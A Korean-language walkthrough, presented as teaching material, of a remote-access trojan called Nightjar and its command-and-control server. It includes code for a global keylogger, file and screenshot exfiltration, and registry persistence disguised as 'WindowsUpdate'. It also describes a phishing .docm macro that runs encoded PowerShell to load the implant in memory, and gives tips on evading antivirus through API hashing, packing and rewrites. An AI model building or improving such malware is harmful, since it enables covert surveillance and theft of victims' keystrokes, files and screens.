# Nightjar 코드 Walkthrough

IT/보안 담당자를 위한 코드 설명. "왜 이렇게 만들었나"에 초점을 둔다.

## 1. 아키텍처

```
┌─────────────────────────────────────────────────────────────────────┐
│  폐쇄망 LAN                                                         │
│                                                                     │
│  ┌──────────────────────┐         ┌──────────────────────────┐     │
│  │  공격자 PC           │         │  피해자 PC (Win10)       │     │
│  │                      │         │                          │     │
│  │  nightjar-c2.exe     │  HTTPS  │  nightjar.exe            │     │
│  │  ┌────────────────┐  │◄──────►│  ┌────────────────────┐  │     │
│  │  │ Flask 서버      │  │  :8443 │  │ Beacon 루프        │  │     │
│  │  │  /beacon       │  │         │  │  5s ± 20% jitter  │  │     │
│  │  │  /admin/*      │  │         │  │  ┌──────────────┐  │  │     │
│  │  │  웹 UI         │  │         │  │  │ modules/     │  │  │     │
│  │  └────────────────┘  │         │  │  │ sysinfo      │  │  │     │
│  │                      │         │  │  │ keylog       │  │  │     │
│  │  브라우저            │         │  │  │ files        │  │  │     │
│  │  (웹 UI 접속)        │         │  │  │ process      │  │  │     │
│  └──────────────────────┘         │  │  │ screenshot   │  │  │     │
│                                   │  │  │ persist      │  │  │     │
│                                   │  │  └──────────────┘  │  │     │
│                                   │  └────────────────────┘  │     │
│                                   └──────────────────────────┘     │
└─────────────────────────────────────────────────────────────────────┘
```

**핵심 질문: 왜 이렇게 나눴나?**

- **C2 서버** = 공격자가 보는 곳. 명령을 보내고 결과를 받는다.
- **임플란트** = 피해자 PC 에 있는 곳. 명령을 받아 실행하고 결과를 보낸다.
- 둘은 **HTTPS + AES-GCM** 으로 통신한다.

## 2. 통신 프로토콜

### 2.1 왜 HTTPS + AES-GCM 이중 암호화?

```
임플란트 ──HTTPS(TLS)──► C2
         └──AES-GCM────► (TLS 안의 페이로드를 다시 암호화)
```

- **TLS** : 전송 중 MITM (맨InTheMiddle) 방지. 폐쇄망이라 CA 인증서가 필요 없다 (self-signed).
- **AES-GCM** : TLS 키가 노출되어도 페이로드를 읽을 수 없게 하는 이중 안전장치.
  - 실전에서는 C2 서버의 TLS 키가 탈취되는 경우가 있다.
  - AES-GCM 키는 첫 체크인 때 1회 교환되고, 이후 모든 통신에 사용된다.

### 2.2 첫 체크인 (키 교환)

```python
# implant/beacon.py
def _checkin(self):
    body = {
        "agent_id": self.agent_id,
        "hostname": ...,
        "username": ...,
        "os_info": ...,
    }
    return self._http_post("/beacon", body)
```

```python
# c2/server.py
@app.route("/beacon", methods=["POST"])
def beacon():
    if agent_id not in self.agents:
        key = generate_key()  # AES-256 키 생성
        self.agents[agent_id] = Agent(agent_id=agent_id, key=key)
        return jsonify({
            "new": True,
            "key": base64.b64encode(key).decode(),  # 키를 임플란트에 전달
        })
```

**주의**: 실전에서는 첫 키 교환도 TLS 로 보호된다. 교육용이라 단순화했다.

### 2.3 명령/응답 흐름

```
1. 임플란트: POST /beacon {agent_id, hostname, ...}
   C2:      200 {commands: [AES-GCM 암호화된 명령], sleep_ms, jitter_pct}

2. 임플란트: 명령 복호화 → 실행 → 결과 생성
   임플란트: POST /beacon {agent_id, response: AES-GCM 암호화된 결과}
   C2:      200 {commands: [...], ...}
```

**왜 응답을 별도 POST 로 보내나?**
- 체크인 POST 에 응답을 끼워넣으면, 명령이 여러 개일 때 응답도 여러 개가 된다.
- 별도 POST 로 보내면 1:1 대응이 명확하다.
- 실전 C2 (Cobalt Strike, Metasploit) 도 비슷한 패턴을 쓴다.

## 3. 임플란트 모듈

### 3.1 sysinfo — "피해자가 누구인가"

```python
# implant/modules/sysinfo.py
def collect():
    return {
        "os": platform.system() + " " + platform.release(),
        "hostname": socket.gethostname(),
        "username": os.environ.get("USERNAME"),
        "ip": _get_ip(),        # 외부 IP (8.8.8.8 UDP 트릭)
        "mac": _get_mac(),
        "cpus": os.cpu_count(),
        "mem_mb": _get_mem(),
    }
```

**교육 포인트**:
- `platform` 모듈로 OS 정보, `socket` 으로 호스트명/IP
- Windows 는 `ctypes` 로 `GlobalMemoryStatusEx` 호출 (RAM 용량)
- macOS/Linux 는 `/proc/meminfo`

### 3.2 keylog — "피해자가 무엇을 입력하나"

```python
# implant/modules/keylog.py
def start():
    # WH_KEYBOARD_LL (저레벨 키보드 훅)
    hook = user32.SetWindowsHookExW(
        WH_KEYBOARD_LL, proc, kernel32.GetModuleHandleW(None), 0
    )
    # 메시지 루프 (훅 콜백을 받기 위해)
    while running:
        user32.GetMessageW(...)
        user32.DispatchMessageW(...)
```

**왜 저레벨 훅인가?**
- 고레벨 훅 (WH_KEYBOARD) 은 같은 프로세스에서만 동작
- 저레벨 훅 (WH_KEYBOARD_LL) 은 전역 — 모든 앱의 키 입력을 잡을 수 있다
- 단점: 메시지 루프가 필요 → 별도 스레드에서 돌린다

**실전 주의**:
- AV 가 `SetWindowsHookExW` 를 감시한다
- 실전에서는 API 해싱 (GetProcAddress 로 직접 주소 계산) 으로 회피

### 3.3 files — "피해자의 파일"

```python
# implant/modules/files.py
def list_dir(path):
    for entry in os.scandir(path):
        out.append({"name": entry.name, "is_dir": entry.is_dir(), "size": ...})

def read_file(path, max_size=10MB):
    with open(path, "rb") as f:
        return {"data_b64": base64.b64encode(f.read()).decode()}
```

**왜 base64인가?**
- 바이너리 파일 (이미지, 문서) 을 JSON 에 넣기 위해
- base64 는 ASCII 로 인코딩 → JSON 안전

### 3.4 process — "피해자 PC 에서 뭐가 돌아가나"

```python
# implant/modules/process.py
def list_processes():
    # psutil → tasklist (Windows) → ps (macOS/Linux)
    for p in psutil.process_iter(["pid", "name", "username"]):
        out.append({"pid": p.pid, "name": p.name(), "user": p.username()})
```

**교육 포인트**:
- `psutil` 이 없으면 OS 네이티브 명령으로 폴백
- Windows: `tasklist /fo csv`
- macOS/Linux: `ps -eo pid,comm`

### 3.5 screenshot — "피해자가 지금 보고 있는 것"

```python
# implant/modules/screenshot.py
def capture():
    with mss.mss() as sct:
        img = sct.grab(sct.monitors[1])  # 주 모니터
        Image.frombytes("RGB", img.size, img.rgb).save(buf, "PNG")
        return {"data_b64": base64.b64encode(buf.getvalue()).decode()}
```

**mss** = cross-platform 스크린샷 라이브러리 (Windows/macOS/Linux)

### 3.6 persist — "재부팅 후에도 살아있기"

```python
# implant/modules/persist.py
def persist():
    # 1. Run 키 (HKCU\Software\Microsoft\Windows\CurrentVersion\Run)
    winreg.SetValueEx(key, "WindowsUpdate", 0, REG_SZ, f'"{exe}"')
    # 2. Startup 폴더 (.lnk)
    shell.CreateShortcut(lnk).TargetPath = exe
```

**왜 두 군데인가?**
- Run 키: 로그인 시 실행
- Startup 폴더: 로그인 시 실행 (Run 키와 중복)
- 둘 중 하나만 지워도 살아남는다

**은폐**: 키 이름을 `WindowsUpdate` 로 지어 작업관리자에서 눈에 안 띄게

## 4. C2 서버

### 4.1 Flask + TLS

```python
# c2/server.py
def run(self, host, port, cert, key):
    self.app.run(
        host=host, port=port,
        ssl_context=(cert, key),  # Flask 내장 TLS
        threaded=True,
    )
```

**왜 waitress 가 아닌가?**
- waitress 는 TLS 미지원
- waitress + TLS 래핑 = accept → handshake 순서 깨짐 (타임아웃)
- Flask 내장 서버는 `ssl_context` 파라미터로 직접 TLS 지원
- 실전에서는 gunicorn + gevent + TLS 또는 nginx reverse proxy

### 4.2 웹 UI

```
GET /                    → admin.html (에이전트 목록 + 명령 버튼)
GET /admin/agents        → JSON (에이전트 목록)
GET /admin/agents/<id>/responses → JSON (응답 목록)
POST /admin/agents/<id>/command  → 명령 전송
GET /admin/agents/<id>/files/<name> → 파일 다운로드
```

**교육 포인트**:
- Flask `render_template` 으로 단일 HTML 파일
- JavaScript `fetch` 로 AJAX (3초마다 자동 갱신)
- 실전에서는 React/Vue SPA + WebSocket

## 5. 유포 벡터 (.docm)

```
피싱메일
  └─ 첨부: invoice.docm
       └─ Word 열기 → "콘텐츠 허용" 클릭
            └─ VBA AutoOpen()
                 └─ WScript.Shell.Run("powershell -enc <base64>")
                      └─ PowerShell:
                           $b = [Convert]::FromBase64String('<exe base64>')
                           $asm = [System.Reflection.Assembly]::Load($b)
                           $asm.EntryPoint.Invoke($null, @())
```

**왜 .docm인가?**
- .docx 는 매크로 불가, .docm 은 매크로 포함
- Word 2016+ 기본, "콘텐츠 허용" 프롬프트만 넘기면 됨
- 실전에서는 .lnk (숏컷) 도 많이 사용 (Word 없이도 실행)

**왜 PowerShell -enc?**
- base64 인코딩 → AV 시그처 회피 (평문 스크립트보다)
- `-NoProfile -WindowStyle Hidden` → 창 안 뜸
- 임플란트 .exe 를 메모리로 로드 (디스크에 안 남김)

## 6. 빌드

```bash
# Windows 10 PC 에서
./build/build_c2.sh       → dist/nightjar-c2.exe  (C2 서버)
./build/build_implant.sh  → dist/nightjar.exe     (임플란트)
```

**PyInstaller 옵션**:
- `--onefile`: 단일 .exe (내부적으로 ZIP + unpacker)
- `--windowed`: GUI 창 안 뜸 (콘솔 없음)
- `--hidden-import`: PyInstaller 가 못 찾는 모듈 명시

**실전 주의**:
- PyInstaller .exe 는 AV 에 잘 걸린다
- 실전에서는 UPX 압축 + 아이콘 변경 + 리소스 편집
- 또는 Go/Rust 로 재작성 (단일 파일, AV 시그처 적음)

## 7. 시연 시나리오

```
1. [공격자 PC] nightjar-c2.exe --port 8443 --no-tls
   → 브라우저: http://192.168.1.10:8443

2. [피해자 PC] nightjar.exe --c2-url http://192.168.1.10:8443
   → C2 에 체크인 (5초마다)

3. [공격자] 웹 UI 에서:
   - 에이전트 목록 확인 (hostname, IP, OS)
   - sysinfo 클릭 → 시스템 정보
   - screenshot 클릭 → 화면 캡처
   - keylog_start → 키로깅 시작
   - (피해자가 이메일 입력...)
   - keylog_stop → 입력된 키 확인
   - file_list → 문서 폴더
   - file_read → 특정 파일
   - shell → "whoami"
   - persist → Run 키 등록
   - exit → 임플란트 종료
```

## 8. 실전 vs 교육 차이

| 항목 | 교육 (이 프로젝트) | 실전 |
|------|-------------------|------|
| TLS | self-signed, 검증 안 함 | CA 인증서 또는 cert pinning |
| 키 교환 | 첫 체크인 때 평문 (TLS 안) | ECDHE (비대칭) |
| 슬립 | 5s 고정 | 30s~5min, jitter 30~50% |
| 프로세스 | PyInstaller .exe | Go/Rust 단일 파일 |
| 유포 | .exe 직접 실행 | .docm/.lnk → PowerShell |
| 유지 | Run 키 + Startup | WMI Event Consumer, Service |
| 은폐 | 프로세스명 변경 | API 해싱, SSDT hook |
| C2 | Flask (Python) | Go/Node.js (경량) |
